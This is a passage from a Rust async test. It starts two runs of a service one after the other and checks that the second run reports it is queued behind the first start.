    let starting = tokio::spawn(async move { svc.start_now(&first.id).await });
    tokio::time::sleep(std::time::Duration::from_millis(300)).await;
    let svc = rig.svc.clone();
    let behind = tokio::spawn({
        let id = second.id.clone();
        async move { svc.start_now(&id).await }
    });
    let shown = tokio::time::timeout(WAIT, async {
        loop {
            let run = rig.fx.core.shown(rig.get(&second).await);
            if run.queue_reason.is_some() {
                return run;
            }
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
    })
    .await
    .expect("the page reads why it waits");
    assert_eq!(shown.queue_reason.as_deref(), Some(crate::runs::service::BEHIND_A_START));
    starting.await.unwrap().unwrap();
    behind.await.unwrap().unwrap();
}
